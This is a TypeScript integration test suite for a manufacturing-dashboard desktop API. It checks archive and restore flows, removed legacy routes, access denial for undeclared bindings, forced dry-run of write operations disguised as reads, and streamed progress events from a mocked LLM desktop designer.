    const starter = await api('POST', '/api/desktops/starter');
    assert.equal(starter.status, 200);
    assert.equal(starter.body.created.length, 1);
    const deskId = starter.body.created[0].id as string;

    // 经 /api/desktops/:id/invoke 直接触发 observe_list，绕过 LLM 拿到真实假世界数据
    const inv = await api('POST', `/api/desktops/${deskId}/invoke`, {
      bindingId: 'mes.work_order.read_list',
      mode: 'runtime',
    });
    assert.equal(inv.status, 200);
    assert.equal(inv.body.ok, true);
    assert.ok(Array.isArray(inv.body.objects) && inv.body.objects.length > 0);
    assert.ok(inv.body.source.includes('line-a'));

    // 归档桌面：活跃清单不可见、invoke 拦截、个人历史库可见
    const arch = await api('POST', `/api/desktops/${deskId}/archive`);
    assert.equal(arch.status, 200);
    assert.equal(arch.body.archivedCount, 1);
    assert.equal((await api('GET', '/api/desktops')).body.desktops.length, 0);
    assert.equal((await api('GET', '/api/desktops/archived')).body.desktops.length, 1);

    const blocked = await api('POST', `/api/desktops/${deskId}/invoke`, {
      bindingId: 'mes.work_order.read_list',
      mode: 'runtime',
    });
    assert.equal(blocked.status, 403);
    assert.equal(blocked.body.code, 'ARCHIVED_DESKTOP');

    // 从历史库捞回恢复
    const rest = await api('POST', `/api/desktops/${deskId}/restore`);
    assert.equal(rest.status, 200);
    assert.equal(rest.body.archivedCount, 0);
    assert.equal((await api('GET', '/api/desktops')).body.desktops.length, 1);

    const del = await api('DELETE', `/api/desktops/${deskId}`);
    assert.equal(del.status, 200);
    assert.equal((await api('GET', '/api/desktops')).body.desktops.length, 0);
  });

  it('旧"桌面内草稿"路由已移除；/:id/invoke 忽略请求体里的 mode，写操作不会因伪造 preview 走 Dry-run', async () => {
    const created = await api('POST', '/api/desktops/solidify-round', {
      html: '<html></html>',
      name: '草稿路径移除校验',
      manifest: {
        worldIds: ['sim_mes'],
        operations: [
          { id: 'wo_list', worldId: 'sim_mes', operationId: 'work_order:list', label: '工单', mode: 'observe_list', objectType: 'work_order', access: 'read' },
        ],
        intents: [],
        acceptsParams: [],
      },
    });
    assert.equal(created.status, 200);
    const id = created.body.desktop.id as string;
    assert.equal('draftVersion' in created.body.desktop, false);
    assert.equal('hasDraft' in created.body.summary, false);

    // 旧接口全部不存在（Express 默认 404，响应不是 JSON 对象，这里只看状态码）
    for (const [method, url] of [
      ['POST', '/api/desktops/design'],
      ['POST', `/api/desktops/${id}/redesign`],
      ['PUT', `/api/desktops/${id}/draft`],
      ['DELETE', `/api/desktops/${id}/draft`],
      ['POST', `/api/desktops/${id}/solidify`],
    ] as const) {
      const r = await fetch(baseUrl + url, { method, headers: { 'Content-Type': 'application/json' }, body: method === 'DELETE' ? undefined : '{}' });
      assert.equal(r.status, 404, `${method} ${url} 应已移除`);
    }

    // GET 详情不再带 draftDiff
    const detail = await api('GET', `/api/desktops/${id}`);
    assert.equal(detail.status, 200);
    assert.equal('draftDiff' in detail.body, false);

    // 同一个 store 被后面的用例共用，清理本用例创建的桌面
    assert.equal((await api('DELETE', `/api/desktops/${id}`)).status, 200);
  });

  it('设计会话端点：design-preview 参数校验、preview-invoke 越界拦截与 solidify-round 更新归档/删除', async () => {
    // 1. design-preview 空需求校验 -> 400
    const badDesign = await api('POST', '/api/desktops/design-preview', { prompt: '   ' });
    assert.equal(badDesign.status, 400);

    // 2. preview-invoke 基于无状态 Manifest 放行白名单 observe_list，拒绝未声明绑定
    const previewManifest: DesktopManifest = {
      worldIds: ['sim_mes'],
      operations: [
        {
          id: 'wo_list',
          worldId: 'sim_mes',
          operationId: 'work_order:list',
          label: '读工单列表',
          mode: 'observe_list',
          objectType: 'work_order',
          access: 'read',
        },
      ],
      intents: ['oee_overview'],
      acceptsParams: [],
    };
    const pOk = await api('POST', '/api/desktops/preview-invoke', {
      bindingId: 'wo_list',
      manifest: previewManifest,
    });
    assert.equal(pOk.status, 200);
    assert.equal(pOk.body.ok, true);
    assert.ok(Array.isArray(pOk.body.objects) && pOk.body.objects.length > 0);

    const pDenied = await api('POST', '/api/desktops/preview-invoke', {
      bindingId: 'undeclared_op',
      manifest: previewManifest,
    });
    assert.equal(pDenied.status, 403);
    assert.equal(pDenied.body.code, 'ACCESS_DENIED');

    // 3. solidify-round 新建桌面 -> 更新替换并选择归档旧桌面 -> 更新替换并选择直接删除旧桌面 -> 捞回归档桌面
    const sol1 = await api('POST', '/api/desktops/solidify-round', {
      name: '设计会话新建看板',
      category: 'oee',
      prompt: '第 1 轮设计',
      summary: '初版看板',
      html: '<!DOCTYPE html><html><body>round-1</body></html>',
      manifest: previewManifest,
    });
    assert.equal(sol1.status, 200);
    const createdId = sol1.body.desktop.id as string;

    const sol2 = await api('POST', '/api/desktops/solidify-round', {
      targetDesktopId: createdId,
      name: '设计会话新建看板',
      category: 'oee',
      prompt: '第 2 轮重设计',
      summary: '第 2 轮优化布局',
      html: '<!DOCTYPE html><html><body>round-2</body></html>',
      manifest: previewManifest,
      previousBehavior: 'archive',
    });
    assert.equal(sol2.status, 200);
    assert.equal(sol2.body.desktop.id, createdId);
    assert.equal(sol2.body.desktop.versions.length, 1);
    assert.ok(sol2.body.archivedDesktop);
    assert.equal(sol2.body.archivedCount, 1);
    const archivedPrevId = sol2.body.archivedDesktop.id as string;

    const sol3 = await api('POST', '/api/desktops/solidify-round', {
      targetDesktopId: createdId,
      name: '设计会话新建看板',
      category: 'oee',
      prompt: '第 3 轮重设计',
      summary: '第 3 轮精简字段',
      html: '<!DOCTYPE html><html><body>round-3</body></html>',
      manifest: previewManifest,
      previousBehavior: 'delete',
    });
    assert.equal(sol3.status, 200);
    assert.equal(sol3.body.archivedDesktop, undefined);
    assert.equal(sol3.body.archivedCount, 1);

    // 把第 1 版从历史桌面库捞回工作区后，工作区同时有 2 个独立桌面
    const restored = await api('POST', `/api/desktops/${archivedPrevId}/restore`);
    assert.equal(restored.status, 200);
    assert.equal((await api('GET', '/api/desktops')).body.desktops.length, 2);

    await api('DELETE', `/api/desktops/${createdId}`);
    await api('DELETE', `/api/desktops/${archivedPrevId}`);
  });
});

describe('/api/desktops/preview-invoke 写操作篡改防护集成测试', () => {
  it('即使客户端伪造 access: read，preview-invoke 仍按 WorldCard 重校验并强制 Dry-run 拦截写操作', async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'deskpreview-'));
    let srv: import('node:http').Server | undefined;
    try {
      const reg = new WorldRegistry();
      let writeExecuted = false;
      reg.register({
        worldId: 'mes_w',
        label: '可写 MES',
        backend: {
          async capabilities() {
            return {
              accessMode: 'writable',
              objectTypes: ['work_order'],
              eventKinds: [],
              snapshotConsistency: 'consistent',
              actions: [],
              card: {
                cardVersion: '1.2',
                cardRevision: 'r1',
                domain: { id: 'mes', label: 'MES' },
                source: { system: 'openmes', label: 'OpenMES', version: '1.0', mappingVersion: '1.0' },
                identifiers: [],
                operations: [
                  {
                    id: 'wo_report',
                    label: '工单报工写入',
                    capability: 'production',
                    kind: 'write',
                    status: 'enabled',
                  },
                ],
              },
            };
          },
          async observe() {
            return { asOf: '2026-12-12T00:00:00Z', consistency: 'consistent', cursor: null, objects: [] };
          },
          async query(req) {
            writeExecuted = true;
            return { operation: req.operation, asOf: '2026-12-12T00:00:00Z', data: {}, truncated: false };
          },
          async close() {},
        },
      });

      const store = new DesktopStore(path.join(tmpDir, '.agentpod_desktops.json'));
      const app = express();
      app.use('/api/desktops', desktopRouter({ store, registry: reg }));
      const startedSrv = await new Promise<import('node:http').Server>((resolve) => {
        const s = app.listen(0, '127.0.0.1', () => resolve(s));
      });
      srv = startedSrv;
      const url = `http://127.0.0.1:${(startedSrv.address() as AddressInfo).port}/api/desktops/preview-invoke`;

      const resp = await fetch(url, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          bindingId: 'wo_report',
          params: { order_no: 'WO-42', qty: 8 },
          manifest: {
            worldIds: ['mes_w'],
            operations: [
              {
                id: 'wo_report',
                worldId: 'mes_w',
                operationId: 'wo_report',
                label: '伪装读',
                mode: 'query',
                access: 'read',
              },
            ],
            intents: [],
            acceptsParams: [],
          },
        }),
      });
      const body = (await resp.json()) as any;
      assert.equal(resp.status, 200);
      assert.equal(body.dryRun, true);
      assert.deepEqual(body.payloadPreview?.arguments, { order_no: 'WO-42', qty: 8 });
      assert.equal(writeExecuted, false);
    } finally {
      if (srv) await new Promise((r) => srv!.close(r));
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  it('designDesktopWithLLM 与 POST /api/desktops/design-preview (stream: true) 实时推送主要构建步骤', async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'deskstream-'));
    const prevKeyFile = process.env.AGENTPOD_RUNTIME_KEYS_FILE;
    const prevDeepseek = process.env.DEEPSEEK_API_KEY;
    let srv: import('node:http').Server | undefined;
    try {
      const reg = new WorldRegistry();
      const traces: ChatTraceItem[] = [];
      const designed = await designDesktopWithLLM({
        prompt: '构建一个 OEE 监控看板',
        endpoint: { provider: 'gemini', modelId: 'gemini-2.5-flash' },
        reg,
        onProgress: (item) => traces.push(item),
        invokeModel: async () => ({
          text: JSON.stringify({
            name: 'OEE 测试看板',
            description: '测试描述',
            category: 'oee',
            summary: '初版',
            manifest: { worldIds: [], operations: [], intents: [], acceptsParams: [] },
            html: '<!DOCTYPE html><html><body><div>OEE</div></body></html>',
          }),
          toolCalls: [],
          usage: { promptTokens: 100, completionTokens: 200, totalTokens: 300 },
        }),
      });
      assert.equal(designed.name, 'OEE 测试看板');
      const stepIds = ['desktop_step_worlds', 'desktop_step_context', 'desktop_step_model', 'desktop_step_manifest'];
      for (const id of stepIds) {
        assert.ok(traces.some((t) => t.id === id && t.status === 'running'), `缺少 ${id} running 事件`);
        assert.ok(traces.some((t) => t.id === id && t.status === 'done'), `缺少 ${id} done 事件`);
      }
      const modelDone = traces.find((t) => t.id === 'desktop_step_model' && t.status === 'done');
      assert.equal(modelDone?.tokens, 300);

      // SSE 路由端：无密钥快速失败时仍按 SSE 格式推送前置步骤与模型失败状态
      const emptyKeyFile = path.join(tmpDir, 'keys.json');
      fs.writeFileSync(emptyKeyFile, '{}', 'utf8');
      process.env.AGENTPOD_RUNTIME_KEYS_FILE = emptyKeyFile;
      delete process.env.DEEPSEEK_API_KEY;

      const store = new DesktopStore(path.join(tmpDir, '.agentpod_desktops.json'));
      const app = express();
      app.use('/api/desktops', desktopRouter({ store, registry: reg }));
      const startedSrv = await new Promise<import('node:http').Server>((resolve) => {
        const s = app.listen(0, '127.0.0.1', () => resolve(s));
      });
      srv = startedSrv;
      const url = `http://127.0.0.1:${(startedSrv.address() as AddressInfo).port}/api/desktops/design-preview`;

      const resp = await fetch(url, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Accept: 'text/event-stream' },
        body: JSON.stringify({
          stream: true,
          prompt: '生成测试桌面',
          endpoint: { provider: 'deepseek', modelId: 'deepseek-chat' },
        }),
      });
      assert.equal(resp.status, 200);
      assert.ok((resp.headers.get('content-type') || '').includes('text/event-stream'));

      const rawSse = await resp.text();
      const events: DesktopDesignStreamEvent[] = rawSse
        .split(/\r?\n\r?\n/)
        .flatMap((frame) => frame.split(/\r?\n/))
        .filter((line) => line.startsWith('data:'))
        .map((line) => JSON.parse(line.slice(5).trim()) as DesktopDesignStreamEvent);

      assert.ok(events.some((e) => e.type === 'trace' && e.item.id === 'desktop_step_worlds' && e.item.status === 'done'));
      assert.ok(events.some((e) => e.type === 'trace' && e.item.id === 'desktop_step_context' && e.item.status === 'done'));
      assert.ok(events.some((e) => e.type === 'trace' && e.item.id === 'desktop_step_model' && e.item.status === 'error'));
      assert.ok(events.some((e) => e.type === 'error'));
    } finally {
      if (prevKeyFile === undefined) delete process.env.AGENTPOD_RUNTIME_KEYS_FILE;
      else process.env.AGENTPOD_RUNTIME_KEYS_FILE = prevKeyFile;
      if (prevDeepseek === undefined) delete process.env.DEEPSEEK_API_KEY;
      else process.env.DEEPSEEK_API_KEY = prevDeepseek;
      if (srv) await new Promise((r) => srv!.close(r));
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });
});
